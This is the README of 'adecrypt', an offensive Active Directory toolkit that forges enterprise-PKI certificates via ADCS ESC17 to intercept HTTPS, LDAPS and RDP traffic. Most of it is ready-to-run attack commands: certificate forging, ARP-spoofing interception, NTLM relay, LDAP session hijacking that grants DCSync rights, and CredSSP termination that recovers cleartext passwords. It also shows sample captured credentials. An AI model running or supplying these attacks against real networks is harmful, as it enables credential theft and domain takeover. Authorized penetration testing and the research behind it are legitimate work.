# adecrypt

**ADCS ESC17 MITM toolkit.** Transparent TLS interception of internal services whose
server certificate is issued by the **enterprise PKI** and trusted by clients, because
ESC17 lets you forge a *Server Authentication* certificate for **any DNS name**.

Once you can present a domain-trusted certificate for an arbitrary hostname, you become
an on-path, alert-free man-in-the-middle for that service. `adecrypt` turns that primitive
into practical capture and session-hijacking across HTTPS, LDAPS and RDP.

> ⚠️ Offensive tool. Use only on a scope you are **explicitly authorized** to test
> (penetration test with written agreement). ARP spoofing and TLS interception are
> intrusive and detectable.

## Research series

`adecrypt` is the tooling behind a four-part research series on ESC17 beyond the WSUS
case. The deep technical rationale (the two-layer transport/authentication model, the
per-protocol transfers and their limits) lives there:

- [Introduction & threat model](https://research.qu35t.pw/en/blog/esc17-introduction-threat-model/)
- [Intercepting internal HTTPS](https://research.qu35t.pw/en/blog/esc17-https-interne/)
- [Hijacking Kerberos sessions over LDAPS](https://research.qu35t.pw/en/blog/esc17-ldaps-session-hijack/)
- [RDP interception and NLA bypass](https://research.qu35t.pw/en/blog/esc17-rdp-nla/)

French versions are available by dropping `/en` from each URL.

## Modes

| Mode | Role |
|------|------|
| `https`  | HTTPS/PKI service MITM: **cleartext credential dump** (Basic, form, Bearer, cookies, API keys) + **NTLM relay** (downgrade Negotiate to NTLM) to `ntlmrelayx` or to adecrypt's own internal NTLM to LDAPS relay with a multi-session LDAP shell (`--ldap-shell`). |
| `ldaps`  | LDAP-over-TLS MITM (636 and StartTLS 389): **simple/PLAIN binds in cleartext**, **NetNTLMv2** capture (`--spnego-downgrade`, hashcat 5600), NTLM relay (`--relay-to`), and the flagship **session hijack** (`--ldap-shell`) that rides an already-authenticated NTLM **or Kerberos** bind. |
| `rdp`    | Native RDP MITM (no external binary): NLA downgrade when possible, and **CredSSP termination** (`--credssp-terminate`) that recovers the **cleartext password** even when NLA is enforced, using a controlled machine account for the Netlogon pass-through. |

## Requirements

- Linux. **root** is required (ARP, iptables) for all three MITM modes (`https`, `rdp`, `ldaps`).
- Python >= 3.9. Core dependencies `scapy`, `cryptography` and `impacket` are installed
  automatically (see below). `impacket` powers the RDP CredSSP Netlogon pass-through
  (`--credssp-terminate`) and the NTLM relay paths.
- Optional:
  - `certipy-ad` for on-the-fly ESC17 cert generation (the `dynamic-certs` extra; used
    **as a library**, never as a subprocess).
- One or more ESC17 certificates for the target FQDN(s), preferably as a certipy `.pfx`,
  or PEM/CRT + key.

## Installation

`adecrypt` is a standard PEP 517 package exposing an `adecrypt` entry point. Core
dependencies (`scapy`, `cryptography`, `impacket`) are pulled in automatically.

**With uv** (recommended):

```bash
uv tool install .                          # from the checkout
uv tool install '.[dynamic-certs]'         # + on-the-fly cert generation (certipy)
uvx --from . adecrypt --help               # run without installing
```

**With pipx:**

```bash
pipx install .
pipx install '.[dynamic-certs]'            # + certipy for on-the-fly cert generation
pipx inject adecrypt certipy-ad            # or add certipy to an existing install
```

**With pip, or no install at all:**

```bash
pip install .                              # provides the `adecrypt` command
# or straight from the checkout, no install:
pip install scapy cryptography impacket
sudo python3 adecrypt.py --help
```

The MITM modes need root. A tool installed by uv/pipx lives in an isolated venv, so run it
by full path under sudo: `sudo "$(command -v adecrypt)" https ...`. On-the-fly cert
generation needs `certipy` in the **same** environment (the `dynamic-certs` extra, or
`pipx inject`); do not fall back to a bare `sudo` on the system python, which would not see it.

## ESC17 certificates

Generate the cert with **SAN = the exact FQDN the client connects to**:

```bash
certipy req -u 'attacker@esc17.local' -p '...' -ca 'ESC17-CA' \
  -template 'VulnTemplateESC17' -dns app.esc17.local -out app
# -> app.pfx (cert + key), pass it to adecrypt with --pfx
```

- **One service**: `--pfx app.pfx`
- **Several services**: `--certdir ./certs/` with one file per FQDN
  (`app.esc17.local.pfx`, `intranet.esc17.local.pfx`, ...). Selection is automatic by
  **SNI** (the name the client asks for), including via the certificate **SAN**.
- A single **wildcard** `*.esc17.local` covers every host in the domain with one
  enrollment (and one CA-side trace). Put the wildcard in the request SAN.
- PEM/CRT still accepted: `--cert x.crt --key x.key`, or `--certdir` with `<fqdn>.pem`/`.crt` + `<fqdn>.key`.

### On-the-fly generation (`https` and `rdp`)

Rather than pre-generating a cert per service, adecrypt can request the ESC17 cert **as it
goes**, one per hostname it sees, through the **certipy library** (no subprocess). Provide
no `--pfx/--cert/--certdir` and pass the CA parameters (the same ones as `certipy req`):

| adecrypt option | certipy equivalent | Role |
|-----------------|--------------------|------|
| `--ca-user`     | `-u`        | auth account to the CA (enables dynamic mode) |
| `--ca-hashes`   | `-hashes`   | NT hash (or `--ca-password`) |
| `--ca-dc-ip`    | `-dc-ip`    | DC IP |
| `--ca-host`     | `-target`   | ADCS server FQDN |
| `--ca-name`     | `-ca`       | CA name |
| `--ca-template` | `-template` | ESC17-vulnerable template |
| `--ca-dns-suffix` | -         | **internal scope**: only generate a cert for these suffixes |

The DNS SAN is **derived per connection** (the SNI for HTTPS, the server FQDN via PTR or
`--rdp-map` for RDP). Each cert is cached in `<logdir>/certs/<fqdn>.pfx` and reused across
runs, so the CA is hit at most once per name. External names (`*.google.com`, ...) are
never sent to the CA.

> If you are already root inside a venv, do **not** re-run with `sudo`: it would fall back
> to the system python without certipy. Run `python3 ...` directly (or `sudo ./venv/bin/python3 ...`).

## `https` - credential capture and NTLM relay

adecrypt reads the **SNI** of each ClientHello before decrypting anything: internal names
are terminated with the ESC17 cert and captured, external names are passed through
end-to-end (no fake cert, no browser warning). It then extracts Basic credentials, Bearer/JWT
tokens, API keys, session cookies and POST login forms into `<logdir>/credentials.txt`.

```bash
sudo python3 adecrypt.py https \
  --targets 10.10.20.12 --gateway 10.10.20.1 --interface eth0 \
  --only-ips 10.10.20.11 --pfx app.pfx
```

```text
[CERT] default identity loaded from app.pfx (SAN: wk01.esc17.local)
[CONN] 10.10.20.12 -> 10.10.20.11:443 (host=wk01.esc17.local)
  >>> [BASIC] admin:BasicAuthPasswordSecret  host=wk01.esc17.local  url=/
```

When the app uses **integrated Windows auth** (`WWW-Authenticate: Negotiate`), adecrypt
rewrites the challenge to **NTLM only** (Kerberos is not relayable) and either relays to
`ntlmrelayx` (`--relay-to HOST:PORT`) or performs the **NTLM to LDAPS relay itself** and
opens its own multi-session LDAP shell:

```bash
sudo python3 adecrypt.py https \
  --targets 10.10.20.12 --gateway 10.10.20.1 --interface eth0 \
  --only-ips 10.10.20.11 --pfx app.pfx \
  --ldap-shell --ldap-dc 10.10.20.10
# then: nc 127.0.0.1 11337   ->   sessions | use <id> | grant_dcsync <user> | set_rbcd ...
```

### Explicit interception (`--intercept`)

Without ARP or REDIRECT, a client can use adecrypt as an HTTPS proxy: it sends `CONNECT host:port`
to this host, adecrypt answers `200`, presents a certificate for that host (chosen by SNI from
`--pfx`, `--certdir` or the `--ca-*` options) and relays the traffic to the real server. Every
host is intercepted, so the client must trust the ESC17 CA. No spoofing is performed, so
`--targets` and `--gateway` are not needed.

```bash
sudo python3 adecrypt.py https --intercept --interface eth0 \
  --pfx app.pfx --proxy-port 8443
# client:  curl -k -x http://<adecrypt-ip>:8443 https://wk01.esc17.local/
```

Plain HTTP requests (not `CONNECT`) get `405 Method Not Allowed`. `--pcap` and `--keylog` work
in this mode too. This mode was tested with `curl` against a local TLS server; it has not been
tested with browsers or with hosts outside the static certificate.

## `ldaps` - cleartext binds and session hijacking

Targets integrations that authenticate to AD over LDAPS/StartTLS (appliances, service
accounts, GLPI, VPN, printers, NAS...). Run on-path of whichever side speaks to the DC.

```bash
sudo python3 adecrypt.py ldaps \
  --targets 10.10.20.11 --gateway 10.10.20.1 --interface eth0 \
  --only-ips 10.10.20.10 --pfx dc01.pfx \
  --ldap-shell
```

- **Simple/PLAIN bind** -> the password appears in cleartext (read before validation).
- **`--ldap-shell`** rides a credentialed **unsealed** bind (NTLM **and Kerberos**): the
  AP-REQ/Type3 is passed **verbatim** (MIC/mechListMIC never touched), the bind succeeds
  legitimately, and because the post-bind LDAP is in the clear inside the TLS we own, the
  authenticated session is seized and driven **as the victim**. Works even against
  Protected Users, since nothing is relayed.

```text
[HIJACK] 10.10.20.11 : credentialed bind OK (GSS/Kerberos) -> post-bind CLEARTEXT (no GSS seal over TLS) -> seizing
[HIJACK] session #1 seized : u:ESC17\Administrator @ 10.10.20.11
LDAP# grant_dcsync nnino
grant_dcsync nnino -> resultCode=0 (success)
```

- **`--spnego-downgrade`** rewrites the SPNEGO NegTokenInit to offer NTLM only, capturing a
  crackable **NetNTLMv2** (`hashcat -m 5600`) from clients that would otherwise speak Kerberos.
- **`--relay-to HOST:PORT`** relays the intercepted NTLM binds to the `ntlmrelayx`
  `ldaprelayserver` instead of riding them.
- **636** is terminated immediately; **389 StartTLS** is upgraded then captured; `--strip`
  refuses StartTLS to force a cleartext bind.

The hijack needs LDAP **channel binding disabled** on the DC. If it is enforced, the CBT
ties the bind to the real DC certificate and the verbatim bind is rejected.

## `rdp` - native RDP MITM

adecrypt terminates the RDP TLS with the ESC17 cert (SAN = server FQDN, so no client
warning). Two paths:

- **NLA downgrade** (default): strip HYBRID/CredSSP to force an SSL session and read the
  Client Info PDU. This dies on a modern patched client (error `0x609`) and on servers that
  enforce NLA. It remains useful only against legacy or unpatched clients.
- **CredSSP termination** (`--credssp-terminate`): accept HYBRID, terminate CredSSP with the
  ESC17 cert, and recover the NTLM session key from the DC via a **Netlogon pass-through**
  with a controlled machine account. The client then delegates its **cleartext password**,
  even with NLA enforced.

```bash
sudo python3 adecrypt.py rdp \
  --targets 10.10.20.12 --gateway 10.10.20.1 --interface eth0 \
  --target 10.10.20.11 --pfx wk01.pfx \
  --credssp-terminate --machine-account 'WK-ATT$' --machine-pass '...' \
  --dc-ip 10.10.20.10 --dc-name DC01 --domain esc17.local
```

```text
[T1] Type3 (AUTHENTICATE) received : ESC17\Administrator ...
[T1][NRPC] alter bind (ALTER_CONTEXT) OK, AES-sealed channel
  >>> [RDP-CREDSSP] ESC17\Administrator : Password1!   (host=10.10.20.12)
```

`--target` accepts a range; without a static cert, adecrypt generates the ESC17 cert per
server (FQDN via PTR, or forced with `--rdp-map IP:FQDN`). CredSSP termination is defeated
by disabled NTLM, Protected Users, Restricted Admin / Remote Credential Guard, or smart-card
auth, all cases where no reusable secret is delegated.

## Live decryption in Wireshark

adecrypt terminates TLS, so on the wire Wireshark sees only ciphertext. Export the TLS keys
with `SSLKEYLOGFILE` and point Wireshark at the file to decrypt **both legs** live:

```bash
sudo SSLKEYLOGFILE=/tmp/adecrypt_keys.log python3 adecrypt.py https \
  --targets 10.10.20.12 --gateway 10.10.20.1 --interface eth0 \
  --only-ips 10.10.20.11 --pfx app.pfx
# Wireshark: Preferences -> Protocols -> TLS -> "(Pre)-Master-Secret log filename"
```

Works for `https`, `ldaps`, `rdp` (both TLS legs are logged).

Or let adecrypt do both steps with `--keylog` and `--pcap`:

```bash
sudo python3 adecrypt.py https --targets ... --gateway ... --interface eth0 \
  --only-ips 10.10.20.11 --pfx app.pfx \
  --keylog ./loot/keys.log --pcap ./loot/https.pcap
# Wireshark: open https.pcap, set the TLS (Pre)-Master-Secret log filename to keys.log
```

- `--keylog FILE` writes the session keys in NSS key log format (created `0600`). Treat it as
  sensitive: it decrypts the captured sessions.
- `--pcap FILE` captures the intercepted TCP ports on `--interface` before REDIRECT, so it
  contains both legs. It works with `--no-spoofing` too.

## Shutdown

A single `Ctrl-C` performs a clean shutdown (ARP restore, NAT rules removed, `ip_forward`
reset). A second `Ctrl-C` forces the kill. Always let the cleanup run so you do not leave
the target network broken.

## Application-layer limits

ESC17 breaks the **TLS transport**. What you get depends on the authentication carried
*inside* the tunnel:

- **Cleartext** (Basic/form/Bearer/API key, LDAP simple bind) -> captured.
- **NTLM** -> NetNTLMv2 to crack or relay, and LDAPS/Kerberos sessions to ride (watch EPA/channel binding).
- **Kerberos** -> not relayable, but an unsealed LDAPS session is still ridable (`--ldap-shell`).
- **Application signing/pinning** (a verified JWT, a pinned client) -> a second layer ESC17 does not touch.

## Project layout

```
adecrypt/
├── adecrypt.py              # no-install launcher
├── pyproject.toml
├── LICENSE
└── src/adecrypt/
    ├── cli.py               # argparse + dispatch
    ├── net.py               # targets, ARP (multi-peer), NAT redirect, clean shutdown
    ├── certs.py             # PFX/PEM/CRT loading + SNI selection + TLS keylog + dynamic cert
    ├── certreq.py           # on-the-fly ESC17 cert generation (certipy library)
    ├── logging_utils.py
    └── modes/
        ├── https.py         # sniffer + request/response proxy + relay
        ├── ldaps.py         # 636/StartTLS MITM + BER bind parsing + session hijack shell
        ├── rdp.py           # SSL downgrade + ESC17 cert + Client Info PDU parsing
        └── rdp_credssp.py   # CredSSP termination + Netlogon pass-through
```

> `sccm` (Management Point MITM + `decode`) and `eap` (802.1X PEAP-MSCHAPv2) are
> work-in-progress and live on the `sccm` and `eap` branches.

## License

MIT. See [LICENSE](LICENSE).

## Credits

Research on undocumented ADCS ESC17 attacks (trusted-TLS impersonation beyond WSUS: HTTPS,
LDAPS, RDP) by:

- **Alexis MARTIN** (qu35t) - [LinkedIn](https://www.linkedin.com/in/alexis-martin3190/), [X](https://x.com/QU35T_TV)
- **Alexis PARET** (nnino) - [LinkedIn](https://www.linkedin.com/in/alexis-paret/), [GitHub](https://github.com/nnnnino)
